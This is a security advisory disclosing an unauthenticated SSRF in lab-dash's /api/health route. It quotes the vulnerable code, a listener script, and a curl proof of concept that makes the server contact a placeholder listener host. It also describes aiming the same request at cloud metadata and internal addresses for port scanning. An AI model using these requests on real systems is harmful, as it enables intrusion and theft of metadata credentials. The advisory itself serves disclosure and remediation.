https://github.com/AnthonyGress/lab-dash/

## Finding 1: Unauthenticated SSRF via the url parameter in /api/health

## Disclosure

 - 5 Nov 2026 - reported via https://github.com/AnthonyGress/lab-dash/security/advisories/GHSA-w73g-wm5g-4j84
 - 1 Dec 2026 - fixed in v2, submission accepted

 <img width="1085" height="1107" alt="image" src="https://github.com/user-attachments/assets/0e66903d-19f5-45fe-9bcb-762b2680d1ac" />


### Version
<= 1.3.8

### CWE
CWE-918: Server-Side Request Forgery

## Summary

The health-check route at `backend/src/routes/health.route.ts` accepts an arbitrary, attacker-controlled `url` query parameter and performs a server-side HTTP request to it with axios. The route has no authentication middleware applied (unlike other sensitive backend routes), and its only hostname validation helper (`isValidHostname`) is used solely on the `ping` code path, never on the default HTTP path. The HTTP path passes `url` directly into `axios.get()` with no scheme check and no block on private, loopback, link-local, or cloud metadata address ranges. Any client that can reach the lab-dash instance, without logging in, can therefore force the backend to make outbound HTTP requests to a destination of its choosing, and read back a binary online/offline verdict based on the response status. This is usable as an internal network and port scanner, and as a way to probe cloud instance metadata services (e.g. 169.254.169.254) or other services on the host/container network that are not meant to be reachable externally.

## Details

`backend/src/routes/health.route.ts`:

```ts
const isValidHostname = (hostname: string): boolean => {
    if (hostname.length === 0 || hostname.length > 253) {
        return false;
    }
    if (isIP(hostname) !== 0) {
        return true;
    }
    return hostname.split('.').every((label) => (
        /^[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?$/.test(label)
    ));
};

healthRoute.get('/', async (req: Request, res: Response): Promise<void> => {
    const { url, type } = req.query;
    if (!url || typeof url !== 'string') {
        res.status(400).json({ status: 'error', message: 'Invalid or missing URL' });
        return;
    }
    const checkType = type as string || 'http';
    try {
        if (checkType === 'ping') {
            const isReachable = await pingHost(url);
            res.json({ status: isReachable ? 'online' : 'offline' });
            return;
        }
        const response = await axios.get(url, {
            timeout: 10000,
            httpsAgent,
            responseType: 'text',
            validateStatus: () => true
        });
        if (response.status >= 200 && response.status < 400) {
            res.json({ status: 'online' });
            return;
        }
    } catch (error) {
        res.json({ status: 'offline' });
    }
});
```

Route registration in `backend/src/routes/index.ts`:

```ts
router.use('/health', healthLimiter, healthRoute);
```

`healthLimiter` is a rate limiter only; no `authenticateToken` or `requireAdmin` middleware guards this route, and the top-level `backend/index.ts` applies no global authentication before mounting `/api`.

## Proof of Concept

Affected versions: confirmed on commit `06ed8d0fe2b3fbb5672b2cbbd6a047b1ee919043` (tag `v1.3.8`).

1. Start a plain TCP listener on a host reachable from the lab-dash instance, on an arbitrary port, for example with this Python script:

```python
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 8999))
s.listen(5)
conn, addr = s.accept()
print("connection from", addr)
print(conn.recv(4096).decode(errors="replace"))
conn.close()
```

2. With no cookie, no Authorization header, and no prior login, send:

```
GET /api/health?url=http://<listener-host>:8999/metadata-fetch-poc HTTP/1.1
Host: <lab-dash-host>:2022
```

for example:

```
curl "http://<lab-dash-host>:2022/api/health?url=http://<listener-host>:8999/metadata-fetch-poc"
```

3. The listener receives an inbound connection and this HTTP request from the lab-dash backend itself:

```
GET /metadata-fetch-poc HTTP/1.1
Accept: application/json, text/plain, */*
User-Agent: axios/1.21.0
Accept-Encoding: gzip, compress, deflate, br
Host: <listener-host>:8999
Connection: keep-alive
```

This confirms the backend issued the outbound request to the supplied URL on behalf of an unauthenticated caller.

4. The same request can be repointed at an internal/loopback/metadata address (169.254.169.254, 127.0.0.1, any RFC1918 address on the deployment's network) and the online/offline response used as a port-scanning oracle against hosts the caller could not otherwise reach directly.

## Impact

An attacker with network access to a lab-dash instance's web UI, without any authentication, can force the server to make outbound HTTP requests to attacker-chosen destinations. This can be used to enumerate internal hosts and ports, reach cloud instance metadata services if the deployment runs on a cloud VM, and reach other containers/services on the same Docker network or host loopback that are not intended to be externally reachable, as a pivot for further exploitation. The default `docker-compose.yml` runs the container privileged with the Docker socket mounted, which increases the blast radius of reaching the container's own network position in typical installs.

## Fix

Fixed in v2 (acknowledged by the maintainer, submission accepted). Note the advisory was initially closed with a generic "closed" action with no classification option visible to the maintainer at the time; after being asked why it wasn't published as valid, the maintainer re-closed it correctly with the fix noted. Suggested remediation per the original report: require authentication on `/api/health`, and regardless of authentication, apply `isValidHostname`-style validation (or a proper DNS-resolution plus IP-range check, since `isValidHostname` only validates syntax, not whether the resolved address is private/loopback/link-local) to the HTTP code path before calling `axios.get()`, denying private, loopback, link-local, and metadata-range destinations by default.
